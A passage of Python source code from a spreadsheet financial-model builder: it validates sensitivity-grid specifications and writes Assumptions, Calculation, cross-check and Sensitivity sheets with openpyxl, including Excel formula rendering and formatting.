            f"`sensitivity.output:` is {out_name!r}, which is not an output. "
            f"Outputs are: {', '.join(out_names) or '(none)'}.")
    for axis in ("rows", "cols"):
        spec = sens.get(axis)
        if not isinstance(spec, dict):
            raise SpecError(
                f"`sensitivity.{axis}:` is missing. Both axes are required, and both should be "
                "assumptions the user was least confident about.")
        aname = as_str(spec.get("assumption"))
        if aname not in names:
            raise SpecError(
                f"`sensitivity.{axis}.assumption:` is {aname!r}, which is not an assumption. "
                f"Assumptions are: {', '.join(names)}.")
        if names[aname].is_text:
            raise SpecError(f"`sensitivity.{axis}`: {aname!r} is a text assumption and cannot be varied.")
        vals = spec.get("values")
        pct = spec.get("pct")
        if (vals is None) == (pct is None):
            raise SpecError(
                f"`sensitivity.{axis}` needs exactly one of `values:` (absolute) or `pct:` "
                "(percentage moves from the base, for example [-20, -10, 0, 10, 20]).")
        seq = vals if vals is not None else pct
        if not isinstance(seq, list) or len(seq) < 2:
            raise SpecError(f"`sensitivity.{axis}` needs at least 2 points.")
        if len(seq) > 11:
            raise SpecError(f"`sensitivity.{axis}` has {len(seq)} points; keep it to 11 or fewer so it stays readable.")
        for v in seq:
            if isinstance(v, bool) or not isinstance(v, (int, float)):
                raise SpecError(f"`sensitivity.{axis}` contains {v!r}, which is not a number.")
        if pct is not None and float(names[aname].value) == 0.0:
            raise SpecError(
                f"`sensitivity.{axis}` varies {aname!r} by percentage, but its value is 0, so "
                "every point on that axis is 0 too and the grid would not vary at all. That is a "
                "table that looks like a sensitivity analysis and is not one. Use `values:` with "
                "absolute numbers instead.")
        if len(set(float(v) for v in seq)) != len(seq):
            raise SpecError(
                f"`sensitivity.{axis}` repeats a point. Duplicate axis points produce identical "
                "rows or columns that look like a result and are not one.")
        base_point = 0.0 if pct is not None else float(names[aname].value)
        if base_point not in set(float(v) for v in seq):
            m.warnings.append(
                f"`sensitivity.{axis}` never evaluates {aname!r} at the value entered on the "
                f"Assumptions sheet ({fmt_num(float(names[aname].value))}), so the grid has no "
                "base row or column and no boxed centre cell. Check 5 on the Notes sheet, which "
                "asks the reader to confirm that cell against the base case, cannot be performed "
                f"on this grid. Add {fmt_num(base_point)} as a point on that axis to get it back.")
    if as_str(sens["rows"].get("assumption")) == as_str(sens["cols"].get("assumption")):
        raise SpecError("`sensitivity.rows` and `sensitivity.cols` vary the same assumption. Use two different ones.")

    # An axis the gridded output never reads
    #
    # The interview picks the two least confident assumptions for the axes and asks
    # separately what single number the model exists to produce, and those two answers do
    # not always meet: a static ratio (staff needed to cover a cost, a break-even count)
    # often ignores the assumption the whole plan turns on, such as how fast the thing
    # ramps. Gridding it anyway prints the same number in every row of that axis and
    # presents it as an analysis, which is the same defect as a `pct:` axis over a zero and
    # is refused for the same reason. Splitting the two -- a headline reported on its own,
    # a different output on the grid -- is the normal way out and is sanctioned in SKILL.md.
    grid_deps = assumptions_behind(m, out_names[out_name])
    for axis in ("rows", "cols"):
        aname = as_str(sens[axis]["assumption"])
        if aname in grid_deps:
            continue
        movable = [o.name for o in m.outputs if aname in assumptions_behind(m, o)]
        alternative = (
            "Put an output on the grid that both axes move: "
            + ", ".join(movable) + " " + ("depends" if len(movable) == 1 else "depend")
            + f" on {aname!r}. The headline the user asked for can still be reported on its "
              "own; say in the handover which number is on the grid and which is the headline."
            if movable else
            f"No output in this model depends on {aname!r} at all, so nothing here can be "
            "gridded against it: either the model is missing the row that connects the two, or "
            "this is not one of the numbers the answer turns on.")
        alternative += (
            f" Or vary an assumption {out_name!r} does depend on: "
            + ", ".join(sorted(grid_deps)) + "."
            if grid_deps else
            f" {out_name!r} reads no assumption at all, so nothing on the Assumptions sheet can "
            "move it and a grid of it is one number repeated. Give it a formula over the inputs, "
            "or grid an output that has one.")
        raise SpecError(
            f"`sensitivity.{axis}` varies {aname!r}, but the gridded output {out_name!r} does "
            f"not depend on it: no formula between them reads that assumption, so every "
            f"{'row' if axis == 'rows' else 'column'} of the grid would print the same number "
            "and the table would present identical cells as an analysis. " + alternative)

    # warnings (not failures)
    #
    # Only assumptions the gridded output actually reads are ranked here. One that it does
    # not read cannot be an axis (the refusal above), so counting it among the weakest would
    # name a pair nobody can build -- the shape that arises whenever an assumption exists
    # only to be the `stated:` side of a cross-check, which is a number the model is
    # deliberately not driven by.
    ranked = sorted(
        [a for a in m.assumptions if not a.is_text and a.name in grid_deps],
        key=lambda a: (CONFIDENCE_ORDER.get(a.confidence, -1), a.name))
    chosen = {as_str(sens["rows"]["assumption"]), as_str(sens["cols"]["assumption"])}
    # BOTH axes are the least confident assumptions, which is what the skill promises the
    # user during the interview. Warning only when neither axis is one of them let the
    # commonest way of getting it wrong through in silence: the number nobody could source
    # goes on one axis and the number that is easiest to explain goes on the other, and the
    # grid then reports a spread narrower than the model's real uncertainty.
    #
    # The test compares confidence LEVELS rather than two particular names, because names
    # break on ties in both directions. Four assumptions can all be `low`, and then no pair
    # of them is more correct than another, so demanding two named ones would false-alarm on
    # the skill's own debt block. But accepting every assumption at or below the second
    # weakest level is too generous the other way: with one `low` and four `medium`, which is
    # the shape of assets/example-spec.yaml, that accepts two mediums and never mentions
    # the low both axes stepped over. Requiring the two levels picked to match the two
    # weakest levels available handles both -- ties are free, a uniquely weak assumption is
    # not.
    if len(ranked) >= 2:
        level = {a.name: CONFIDENCE_ORDER.get(a.confidence, -1) for a in ranked}
        outside = max(CONFIDENCE_ORDER.values()) + 1      # a text assumption, or an unknown name
        need = sorted(level[a.name] for a in ranked[:2])
        if sorted(level.get(c, outside) for c in chosen) != need:
            # need[0] < need[1] can only happen when exactly one assumption sits at need[0],
            # since a second one there would have made ranked[1] the same level.
            floor = sorted(n for n, v in level.items() if v == need[0])
            nxt = sorted(n for n, v in level.items() if v == need[1])
            expected = ("both axes should come from " + ", ".join(floor)
                        if need[0] == need[1] else
                        "one axis should be " + floor[0] + " and the other should come from "
                        + ", ".join(nxt))
            # an assumption with no `confidence:` sorts below `low`, so say that out loud
            # rather than calling it the least confident one, which it never claimed to be
            unstated = sorted(n for n, v in level.items() if v < 0 and n in set(floor) | set(nxt))
            aside = ("" if not unstated else
                     " (" + ", ".join(unstated) + (" state" if len(unstated) > 1 else " states")
                     + " no `confidence:`, which ranks as less certain than `low`; give "
                     + ("them" if len(unstated) > 1 else "it")
                     + " one if that is not what you meant)")
            m.warnings.append(
                "sensitivity axes are " + ", ".join(sorted(chosen)) + ", which are not the two "
                "least confident assumptions the gridded output depends on: " + expected + aside + ", so that the grid moves "
                "the two numbers the user was least sure of. Confirm with the user that this is "
                "deliberate.")
    for a in m.assumptions:
        if a.fmt.startswith("percent") and not a.is_text and abs(float(a.value)) > 1.5:
            m.warnings.append(
                f"assumption {a.name!r} is formatted as a percentage but its value is "
                f"{fmt_num(float(a.value))}. Percentages go in as decimals (0.06 for 6 percent).")
    for a in m.assumptions:
        if not a.sourced:
            m.warnings.append(f"assumption {a.name!r} has no source and is flagged in the workbook.")
    if not m.checks_declared:
        m.warnings.append(
            "no `cross_checks:` block. This model says nothing about whether its assumptions can "
            "all be true at once. Any quantity you can derive two ways (a price, a yield and an "
            "income; a headcount, a cost per head and a total; a volume, a price and a revenue) "
            "belongs in a cross-check. Write `cross_checks: []` if you have been through the "
            "assumptions and nothing here is over-determined.")


# --------------------------------------------------------------------------
# layout
# --------------------------------------------------------------------------

A_HDR_ROW = 6
A_FIRST = 7
A_COLS = ["Assumption", "Value", "Unit", "Where it came from", "Confidence",
          "How often it changes", "Status", "Name used in formulas"]

C_HDR_ROW = 5
C_FIRST = 6
C_VAL_COL = 3  # column C


class Layout:
    def __init__(self, m: Model):
        self.m = m
        for i, a in enumerate(m.assumptions):
            a.row = A_FIRST + i
        r = C_FIRST
        for line in m.lines:
            line.row = r
            r += 1
        self.outputs_header_row = r + 1
        r = self.outputs_header_row + 1
        for out in m.outputs:
            out.row = r
            r += 1
        self.checks_header_row = 0
        self.checks_col_row = 0
        if m.checks:
            self.checks_header_row = r + 1
            self.checks_col_row = self.checks_header_row + 1
            r = self.checks_col_row + 1
            for cc in m.checks:
                cc.row = r
                cc.derived.row = r
                cc.stated.row = r
                r += 2          # the two derivations, then the line recording the decision
        self.calc_end_row = r - 1
        self.n_cols = max(1, len(m.periods))

    def col(self, period: int) -> int:
        return C_VAL_COL + period

    def letter(self, period: int) -> str:
        return get_column_letter(self.col(period))

    @property
    def last_col(self) -> int:
        wide = self.col(2) if self.m.checks else 0
        return max(self.col(self.n_cols - 1), wide)


# --------------------------------------------------------------------------
# rendering formulas
# --------------------------------------------------------------------------

def render(node, period: int, lay: Layout, subs: dict[str, str] | None = None,
           expand: bool = False, parent_prec: int = 0, right: bool = False,
           depth: int = 0) -> str:
    """Render an AST node as an Excel formula body.

    expand=False -> reference other rows by cell (used on the Calculation sheet).
    expand=True  -> inline the whole dependency chain (used by the sensitivity grid).
    """
    if depth > 60:
        raise SpecError(
            "a formula nests more than 60 levels deep. Inlining it for the sensitivity grid "
            "would exceed what Excel accepts. Split the long expression into two or three "
            "named calculation rows, which is more readable anyway.")
    m = lay.m
    kind = node[0]

    if kind == "num":
        return fmt_num(node[1])

    if kind == "paren":
        return "(" + render(node[1], period, lay, subs, expand, 0, False, depth + 1) + ")"

    if kind == "neg":
        inner = render(node[1], period, lay, subs, expand, 3, False, depth + 1)
        # Excel binds unary minus tighter than ^ and this language does not: -a^2 means
        # -(a^2) here and (-a)^2 in the saved file. Without these brackets the console
        # prints one number and the spreadsheet computes another, with nothing to see.
        if node[1][0] == "bin" and node[1][1] == "^":
            inner = "(" + inner + ")"
        s = "-" + inner
        return "(" + s + ")" if parent_prec >= 2 else s

    if kind == "bin":
        op = node[1]
        prec = PREC[op]
        left = render(node[2], period, lay, subs, expand, prec, False, depth + 1)
        rgt = render(node[3], period, lay, subs, expand, prec, True, depth + 1)
        s = f"{left}{op}{rgt}"
        if prec < parent_prec or (prec == parent_prec and right and op in "-/^"):
            return "(" + s + ")"
        return s

    if kind == "name":
        target = m.by_name(node[1])
        if isinstance(target, Assumption):
            if subs and target.name in subs:
                return subs[target.name]
            return target.name
        if expand:
            return "(" + expand_line(target, period, lay, subs, depth + 1) + ")"
        return f"{lay.letter(period)}{target.row}" if not target.is_output else \
            f"{lay.letter(0)}{target.row}"

    if kind == "call":
        fname, args = node[1], node[2]
        if fname == "prev":
            target = m.by_name(args[0][1])
            if period == 0:
                raise SpecError(f"prev({target.name}) used in the first period.")
            if expand:
                return "(" + expand_line(target, period - 1, lay, subs, depth + 1) + ")"
            return f"{lay.letter(period - 1)}{target.row}"
        if fname in ("sum", "average"):
            target = m.by_name(args[0][1])
            if expand:
                parts = [expand_line(target, p, lay, subs, depth + 1) for p in range(lay.n_cols)]
                joined = "+".join("(" + p + ")" for p in parts)
                if fname == "average":
                    return f"({joined})/{lay.n_cols}"
                return "(" + joined + ")"
            rng = f"{lay.letter(0)}{target.row}:{lay.letter(lay.n_cols - 1)}{target.row}"
            return f"{EXCEL_FUNC[fname]}({rng})"
        if fname in ("min", "max") and len(args) == 1 and args[0][0] == "name":
            target = m.by_name(args[0][1])
            if isinstance(target, Line) and not target.is_output:
                # the worst (or best) period of a row: MIN over its period columns
                if expand:
                    parts = [expand_line(target, p, lay, subs, depth + 1)
                             for p in range(lay.n_cols)]
                    return f"{EXCEL_FUNC[fname]}(" + ",".join("(" + p + ")" for p in parts) + ")"
                rng = f"{lay.letter(0)}{target.row}:{lay.letter(lay.n_cols - 1)}{target.row}"
                return f"{EXCEL_FUNC[fname]}({rng})"
        if fname in ("first", "last"):
            target = m.by_name(args[0][1])
            p = 0 if fname == "first" else lay.n_cols - 1
            if expand:
                return "(" + expand_line(target, p, lay, subs, depth + 1) + ")"
            return f"{lay.letter(p)}{target.row}"
        rendered = [render(a, period, lay, subs, expand, 0, False, depth + 1) for a in args]
        return f"{EXCEL_FUNC[fname]}({','.join(rendered)})"

    raise SpecError(f"internal: cannot render node {node!r}")


def expand_line(line: Line, period: int, lay: Layout, subs, depth: int) -> str:
    ast = line.first_ast if (period == 0 and line.first_ast is not None) else line.ast
    if period == 0 and line.first_ast is None:
        uses_prev = any(f == "prev" for f, _ in walk_calls(line.ast))
        if uses_prev:
            raise SpecError(
                f"calculation {line.name!r} uses prev() in the first period without a first_formula.")
    return render(ast, period, lay, subs, True, 0, False, depth + 1)


# --------------------------------------------------------------------------
# workbook writing
# --------------------------------------------------------------------------

def money_format(m: Model, fmt: str) -> str:
    base = NUMBER_FORMATS[fmt]
    if fmt.startswith("money") and m.currency:
        sym = CURRENCY_SYMBOLS.get(m.currency, m.currency + " ")
        return base.replace("#,##0", f'"{sym}"#,##0')
    return base


PAPER = "FFFFFF"


def paint_canvas(ws, last_row: int, last_col: int) -> None:
    """Lay an explicit white page under the used range.

    Every text cell in this workbook carries an explicit dark ink colour. A sheet
    that relies on the application's default background renders dark-ink-on-dark
    in a dark-mode spreadsheet app. Painting the page white makes each sheet read
    as the same document on screen in either mode and on paper.
    """
    white = PatternFill("solid", fgColor=PAPER)
    for r in range(1, last_row + 3):
        for c in range(1, last_col + 2):
            cell = ws.cell(row=r, column=c)
            if cell.fill is None or cell.fill.fill_type != "solid":
                cell.fill = white


def page_setup(ws, title_rows: str | None = None) -> None:
    """Make the sheet print on one page wide, with headers repeated."""
    from openpyxl.worksheet.properties import PageSetupProperties
    ws.page_setup.orientation = "landscape"
    ws.page_setup.fitToWidth = 1
    ws.page_setup.fitToHeight = 0
    ws.sheet_properties.pageSetUpPr = PageSetupProperties(fitToPage=True)
    ws.page_margins.left = ws.page_margins.right = 0.4
    ws.page_margins.top = ws.page_margins.bottom = 0.5
    if title_rows:
        ws.print_title_rows = title_rows
    ws.oddFooter.right.text = "Page &P of &N"
    ws.oddFooter.left.text = "&A"


def title_block(ws, title: str, subtitle: str, width: int) -> None:
    put_at(ws, "A1", title).font = Font(name=FONT, size=15, bold=True, color=INK)
    put_at(ws, "A2", subtitle).font = Font(name=FONT, size=9, italic=True, color=MUTED)
    ws.row_dimensions[1].height = 22
    ws.row_dimensions[3].height = 6


def header_row(ws, row: int, labels: list[str], start_col: int = 1) -> None:
    for i, label in enumerate(labels):
        c = put_text(ws, row, start_col + i, label)
        c.font = Font(name=FONT, size=9, bold=True, color="FFFFFF")
        c.fill = PatternFill("solid", fgColor=INK)
        c.alignment = Alignment(vertical="center", wrap_text=True,
                                horizontal="left" if i == 0 else "center")
    ws.row_dimensions[row].height = 28


def write_assumptions(wb, m: Model, lay: Layout, stamp: str) -> None:
    ws = wb.active
    ws.title = "Assumptions"
    title_block(ws, m.title + " - Assumptions", "Every number in this model lives on this sheet. "
                "Change a value here and every other sheet updates.", 8)
    put_at(ws, "A4", f"Built {stamp} from {m.spec_name}. Blue cells are inputs. "
                     "Amber cells have no source.").font = Font(name=FONT, size=9, color=MUTED)
    header_row(ws, A_HDR_ROW, A_COLS)

    for a in m.assumptions:
        r = a.row
        lc = put_text(ws, r, 1, a.label)
        lc.font = Font(name=FONT, size=10, color=INK)
        lc.alignment = Alignment(vertical="center", wrap_text=True)
        if a.is_text:
            vc = put_text(ws, r, 2, a.value)
        else:
            vc = ws.cell(row=r, column=2, value=a.value)
        vc.font = Font(name=FONT, size=10, bold=True, color=INPUT_TEXT)
        vc.fill = PatternFill("solid", fgColor=INPUT_FILL if a.sourced else WARN_FILL)
        vc.border = BOX
        vc.alignment = Alignment(horizontal="left" if a.is_text else "right",
                                 vertical="center", wrap_text=a.is_text)
        if not a.is_text and a.fmt:
            vc.number_format = money_format(m, a.fmt)
        put_text(ws, r, 3, a.unit)
        put_text(ws, r, 4, a.source or "NO SOURCE GIVEN")
        put_text(ws, r, 5, a.confidence)
        put_text(ws, r, 6, a.changes)
        status = put_text(ws, r, 7, "sourced" if a.sourced else "UNSOURCED")
        put_text(ws, r, 8, a.name)
        for col in (3, 4, 5, 6, 7, 8):
            cell = ws.cell(row=r, column=col)
            cell.font = Font(name=FONT, size=9, color=MUTED)
            cell.alignment = Alignment(
                vertical="center", wrap_text=(col == 4), indent=1 if col in (3, 4) else 0,
                horizontal="center" if col in (5, 6, 7) else "left")
        ws.cell(row=r, column=8).font = Font(name=FONT, size=9, color=MUTED, italic=True)
        if not a.sourced:
            status.font = Font(name=FONT, size=9, bold=True, color=WARN_TEXT)
            status.fill = PatternFill("solid", fgColor=WARN_FILL)
            ws.cell(row=r, column=4).font = Font(name=FONT, size=9, bold=True, color=WARN_TEXT)
            vc.comment = Comment(
                "UNSOURCED ASSUMPTION\n\nNo source was given for this number. It was supplied "
                "from memory or estimated. Confirm it before this model is used for a decision.",
                "Model builder", height=140, width=260)
        if a.confidence == "low" and a.sourced:
            ws.cell(row=r, column=5).font = Font(name=FONT, size=9, bold=True, color=WARN_TEXT)

    widths = {"A": 38, "B": 17, "C": 19, "D": 46, "E": 12, "F": 20, "G": 13, "H": 26}
    for col, w in widths.items():
        ws.column_dimensions[col].width = w
    ws.freeze_panes = f"B{A_FIRST}"
    ws.sheet_view.showGridLines = False
    paint_canvas(ws, A_FIRST + len(m.assumptions), 8)
    page_setup(ws, f"{A_HDR_ROW}:{A_HDR_ROW}")

    for a in m.assumptions:
        wb.defined_names.add(DefinedName(a.name, attr_text=f"Assumptions!$B${a.row}"))


def write_calculation(wb, m: Model, lay: Layout) -> None:
    ws = wb.create_sheet("Calculation")
    title_block(ws, m.title + " - Calculation",
                "No number is typed on this sheet. Every cell below is a formula pointing at the "
                "Assumptions sheet.", 4)
    heads = ["Line", "Unit"] + (m.periods if m.periods else ["Value"])
    header_row(ws, C_HDR_ROW, heads)

    def write_line(line: Line, band: bool) -> None:
        # working rows carry the structure (a period counter, a flag, a constant) and
        # are not results; they are set in grey italic so a reader scanning the sheet
        # does not mistake one for an answer.
        ink = MUTED if line.helper else INK
        put_text(ws, line.row, 1, line.label).font = Font(
            name=FONT, size=10, bold=line.is_output, italic=line.helper, color=ink)
        u = put_text(ws, line.row, 2, line.unit)
        u.font = Font(name=FONT, size=9, color=MUTED)
        u.alignment = Alignment(horizontal="center", vertical="center")
        cols = range(lay.n_cols) if not line.is_output else [0]
        for p in cols:
            body = render(line.first_ast if (p == 0 and line.first_ast is not None) else line.ast,
                          p, lay)
            cell = ws.cell(row=line.row, column=lay.col(p), value="=" + body)
            cell.number_format = money_format(m, line.fmt)
            cell.font = Font(name=FONT, size=10, bold=line.is_output,
                             italic=line.helper, color=ink)
            cell.alignment = Alignment(horizontal="right")
            if line.is_output:
                cell.fill = PatternFill("solid", fgColor=OUT_FILL)
                cell.border = OVER
            elif band:
                cell.fill = PatternFill("solid", fgColor=BAND_FILL)
        if band and not line.is_output:
            for c in (1, 2):
                ws.cell(row=line.row, column=c).fill = PatternFill("solid", fgColor=BAND_FILL)

    for i, line in enumerate(m.lines):
        write_line(line, band=(i % 2 == 1))

    hr = lay.outputs_header_row
    ws.cell(row=hr, column=1, value="Outputs").font = Font(name=FONT, size=10, bold=True, color=INK)
    ws.cell(row=hr, column=1).border = UNDER
    for c in range(2, lay.col(lay.n_cols - 1) + 1):
        ws.cell(row=hr, column=c).border = UNDER
    for out in m.outputs:
        write_line(out, band=False)

    write_cross_checks(ws, m, lay)

    foot = lay.calc_end_row + 2
    ws.cell(row=foot, column=1,
            value="Outputs are single values and sit in the first value column.").font = Font(
        name=FONT, size=9, italic=True, color=MUTED)
    if any(line.helper for line in m.lines):
        foot += 1
        ws.cell(row=foot, column=1, value=(
            "Rows in grey italic are working rows: a period counter, a switch, or a figure held "
            "constant so a formula can reference it. They are structure, not results.")).font = Font(
            name=FONT, size=9, italic=True, color=MUTED)

    ws.column_dimensions["A"].width = 38
    ws.column_dimensions["B"].width = 14
    for p in range(max(lay.n_cols, 3 if m.checks else 0)):
        ws.column_dimensions[lay.letter(p)].width = 16
    ws.freeze_panes = f"{lay.letter(0)}{C_FIRST}"
    ws.sheet_view.showGridLines = False
    paint_canvas(ws, foot, lay.last_col)
    page_setup(ws, f"{C_HDR_ROW}:{C_HDR_ROW}")


def write_cross_checks(ws, m: Model, lay: Layout) -> None:
    """The output contract: quantities this model derives two ways, both live.

    Each check writes the model's own derivation, the figure the source stated, and
    the difference between them as formulas, so the comparison survives every later
    edit to the assumptions instead of being a sentence that was true once.
    """
    if not m.checks:
        return
    hr = lay.checks_header_row
    ws.cell(row=hr, column=1, value="Cross-checks: quantities this model derives two ways").font = \
        Font(name=FONT, size=10, bold=True, color=INK)
    ws.cell(row=hr, column=1).border = UNDER
    for c in range(2, lay.last_col + 1):
        ws.cell(row=hr, column=c).border = UNDER

    cr = lay.checks_col_row
    for offset, head in enumerate(["Derived by this model", "Stated by the source", "Difference"]):
        hc = put_text(ws, cr, lay.col(offset), head)
        hc.font = Font(name=FONT, size=9, bold=True, color=MUTED)
        hc.alignment = Alignment(horizontal="right", wrap_text=True)

    for cc in m.checks:
        put_text(ws, cc.row, 1, cc.label).font = Font(name=FONT, size=10, color=INK)
        put_text(ws, cc.row, 2, cc.derived.unit).font = Font(name=FONT, size=9, color=MUTED)
        for offset, side in ((0, cc.derived), (1, cc.stated)):
            cell = ws.cell(row=cc.row, column=lay.col(offset),
                           value="=" + render(side.ast, 0, lay))
            cell.number_format = money_format(m, side.fmt)
            cell.font = Font(name=FONT, size=10, color=INK)
            cell.alignment = Alignment(horizontal="right")
            cell.fill = PatternFill("solid", fgColor=OUT_FILL)
        gap = ws.cell(row=cc.row, column=lay.col(2),
                      value=f"={lay.letter(0)}{cc.row}-{lay.letter(1)}{cc.row}")
        gap.number_format = money_format(m, cc.derived.fmt)
        gap.font = Font(name=FONT, size=10, bold=True, color=INK)
        gap.alignment = Alignment(horizontal="right")
        gap.fill = PatternFill("solid", fgColor=OUT_FILL)
        note = (cc.resolution or
                "Both derivations agreed when this workbook was built.")
        rc = put_text(ws, cc.row + 1, 1, "Which one the model is driven by: " + note)
        rc.font = Font(name=FONT, size=9, italic=True, color=MUTED)
        rc.alignment = Alignment(wrap_text=True, vertical="top")


SENS_MULT_ROW = 11
SENS_HDR_ROW = 12
SENS_FIRST_ROW = 13


def write_sensitivity(wb, m: Model, lay: Layout) -> str:
    ws = wb.create_sheet("Sensitivity")
    sens = m.sens
    out = m.by_name(as_str(sens["output"]))
    row_spec, col_spec = sens["rows"], sens["cols"]
    row_a = m.by_name(as_str(row_spec["assumption"]))
    col_a = m.by_name(as_str(col_spec["assumption"]))
    row_vals = row_spec.get("values") or row_spec.get("pct")
    col_vals = col_spec.get("values") or col_spec.get("pct")
    row_is_pct = row_spec.get("values") is None
    col_is_pct = col_spec.get("values") is None

    title_block(ws, m.title + " - Sensitivity",
                "How the headline output moves when the two least certain assumptions move. "
                "Every cell is a live formula, not a snapshot.", 6)

    put_at(ws, "A5", "Output shown")
    put_at(ws, "B5", out.label)
    put_at(ws, "A6", "Base case")
    ws["B6"] = f"=Calculation!{lay.letter(0)}{out.row}"
    ws["B6"].number_format = money_format(m, out.fmt)
    put_at(ws, "A7", "Down the side")
    put_at(ws, "B7", f"{row_a.label} ({row_a.confidence} confidence, changes {row_a.changes})")
    put_at(ws, "A8", "Across the top")
    put_at(ws, "B8", f"{col_a.label} ({col_a.confidence} confidence, changes {col_a.changes})")
    for r in range(5, 9):
        ws.cell(row=r, column=1).font = Font(name=FONT, size=9, bold=True, color=MUTED)
        ws.cell(row=r, column=2).font = Font(name=FONT, size=10, color=INK)
    ws["B6"].font = Font(name=FONT, size=13, bold=True, color=INK)
    ws["B6"].alignment = Alignment(horizontal="left")
    # An axis given as `values:` is a fixed list of numbers: it does not follow the
    # assumption it varies. Editing that assumption moves the base case and leaves the
    # grid where it was built, so every instruction on this sheet that sends the reader
    # to the boxed centre cell has to say so, or a correct workbook reads as a broken one.
    frozen = [a.label for a, is_pct in ((row_a, row_is_pct), (col_a, col_is_pct)) if not is_pct]
    frozen_note = (
        " Axes given as absolute values (" + ", ".join(frozen) + ") are fixed lists and do not "
        "follow the Assumptions sheet: change one of those assumptions and the base case moves "
        "while the grid stays where it was built." if frozen else "")
    has_centre = all(i is not None for i in base_indices(m))
    put_at(ws, "A9", ("The green row and column are the assumptions as they were entered when "
                      "this workbook was built. The boxed cell where they cross is the base case "
                      "and must equal the Calculation sheet exactly."
                      if has_centre else
                      "A green row or column marks an axis point that matches the Assumptions "
                      "sheet. This grid has no boxed centre cell: the two axes never both sit at "
                      "the values entered, so no cell here recomputes the base case and nothing "
                      "in the grid can be checked against the Calculation sheet.") +
           frozen_note).font = Font(
        name=FONT, size=9, italic=True, color=MUTED)

    n_rows, n_cols = len(row_vals), len(col_vals)
    first_grid_col = 3

    # multipliers / explicit-value strip
    if col_is_pct:
        put_text(ws, SENS_MULT_ROW, 2, "Move applied").font = Font(
            name=FONT, size=8, italic=True, color=MUTED)
    for j, v in enumerate(col_vals):
        cl = get_column_letter(first_grid_col + j)
        if col_is_pct:
            mc = ws.cell(row=SENS_MULT_ROW, column=first_grid_col + j, value=float(v) / 100.0)
            mc.number_format = "+0.0%;-0.0%;0.0%"
            mc.font = Font(name=FONT, size=8, color=MUTED)
            mc.alignment = Alignment(horizontal="center")
            hc = ws.cell(row=SENS_HDR_ROW, column=first_grid_col + j,
                         value=f"={col_a.name}*(1+{cl}${SENS_MULT_ROW})")
        else:
            hc = ws.cell(row=SENS_HDR_ROW, column=first_grid_col + j, value=float(v))
        hc.number_format = money_format(m, col_a.fmt or "number")
        hc.font = Font(name=FONT, size=9, bold=True, color=INK)
        hc.alignment = Alignment(horizontal="center")
        hc.border = UNDER

    if row_is_pct:
        put_text(ws, SENS_HDR_ROW, 1, "Move").font = Font(
            name=FONT, size=8, italic=True, color=MUTED)
    for i, v in enumerate(row_vals):
        r = SENS_FIRST_ROW + i
        if row_is_pct:
            mc = ws.cell(row=r, column=1, value=float(v) / 100.0)
            mc.number_format = "+0.0%;-0.0%;0.0%"
            mc.font = Font(name=FONT, size=8, color=MUTED)
            hc = ws.cell(row=r, column=2, value=f"={row_a.name}*(1+$A{r})")
        else:
            hc = ws.cell(row=r, column=2, value=float(v))
        hc.number_format = money_format(m, row_a.fmt or "number")
        hc.font = Font(name=FONT, size=9, bold=True, color=INK)
        hc.alignment = Alignment(horizontal="right")

    corner = ws.cell(row=SENS_HDR_ROW, column=2, value=f"=Calculation!{lay.letter(0)}{out.row}")
    corner.number_format = money_format(m, out.fmt)
    corner.font = Font(name=FONT, size=9, bold=True, color=MUTED)
    corner.border = UNDER
    corner.comment = Comment(
        "Base case: the output using the assumptions exactly as entered.", "Model builder",
        height=90, width=220)

    base_row_idx = next((i for i, v in enumerate(row_vals)
                         if (row_is_pct and float(v) == 0.0)
                         or (not row_is_pct and float(v) == float(row_a.value))), None)
    base_col_idx = next((j for j, v in enumerate(col_vals)
                         if (col_is_pct and float(v) == 0.0)
                         or (not col_is_pct and float(v) == float(col_a.value))), None)

    for i in range(n_rows):
        for j in range(n_cols):
            r = SENS_FIRST_ROW + i
            cl = get_column_letter(first_grid_col + j)
            subs = {row_a.name: f"$B{r}", col_a.name: f"{cl}${SENS_HDR_ROW}"}
            body = render(out.ast, 0, lay, subs, expand=True)
            formula = "=" + body
            if len(formula) > 8000:
                # "Choose a simpler output" is not actionable on its own: the person reading
                # this cannot see which of their outputs is shallower without building each
                # one. Measure them here, on the same two axes, and name the ones that fit.
                # Only outputs that read BOTH axis assumptions are offered -- anything else
                # would just trade this refusal for the axis-does-not-reach-the-output one.
                axis_names = {row_a.name, col_a.name}
                fits = []
                for other in m.outputs:
                    if other.name == out.name or other.ast is None:
                        continue
                    if not axis_names <= assumptions_behind(m, other):
                        continue
                    try:
                        size = len("=" + render(other.ast, 0, lay, subs, expand=True))
                    except (SpecError, RecursionError):
                        continue
                    if size <= 8000:
                        fits.append((size, other.name))
                fits.sort()
                if fits:
                    way_out = (
                        "Put a shallower output on the grid: on these same two axes "
                        + ", ".join(f"{n} costs {s:,}" for s, n in fits)
                        + ". The output you asked for is still reported as the headline on its "
                          "own; say in the handover which number is on the grid and which is "
                          "the headline.")
                else:
                    way_out = (
                        "No other output in this model fits on these two axes either. Split the "
                        "deepest row into two named calculation rows, or add an output that "
                        "reads both axes with a shorter chain under it (a single period figure "
                        f"such as last({m.lines[-1].name}) rather than a min() or a sum() over "
                        "all of them, which inlines every period).")
                raise SpecError(
                    f"the sensitivity grid formula for {out.name!r} expands to {len(formula)} "
                    "characters. Excel accepts 8192 and this builder stops at 8000 to leave "
                    "room, and the whole model is inlined into every one of these cells, so "
                    "what costs the characters is the depth of the chain under this output "
                    "rather than the number of periods. " + way_out
                    + " Shortening the model works too, but it changes the question the user "
                      "asked; swapping the gridded output does not.")
            m.grid_chars = max(m.grid_chars, len(formula))
            cell = ws.cell(row=r, column=first_grid_col + j, value=formula)
            cell.number_format = money_format(m, out.fmt)
            cell.font = Font(name=FONT, size=10, color=INK)
            cell.border = BOX
            cell.alignment = Alignment(horizontal="right")
            if i == base_row_idx and j == base_col_idx:
                # the one check the reader is told to perform: this must equal the base case
                cell.fill = PatternFill("solid", fgColor=CENTRE_FILL)
                cell.font = Font(name=FONT, size=10, bold=True, color=INK)
                cell.border = Border(left=Side(style="medium", color=INK),
                                     right=Side(style="medium", color=INK),
                                     top=Side(style="medium", color=INK),
                                     bottom=Side(style="medium", color=INK))
                cell.comment = Comment(
                    "BASE CASE. This cell recomputes the model with both axis assumptions at "
                    "the values the Assumptions sheet held when the workbook was built, so it "
                    "must equal the Base case above and the Calculation sheet exactly. If it "
                    "does not, do not use this grid." + frozen_note,
                    "Model builder", height=140, width=280)
            elif i == base_row_idx or j == base_col_idx:
                cell.fill = PatternFill("solid", fgColor=BASE_FILL)
    # mark the axis headers that sit on the base row and base column
    if base_row_idx is not None:
        hb = ws.cell(row=SENS_FIRST_ROW + base_row_idx, column=2)
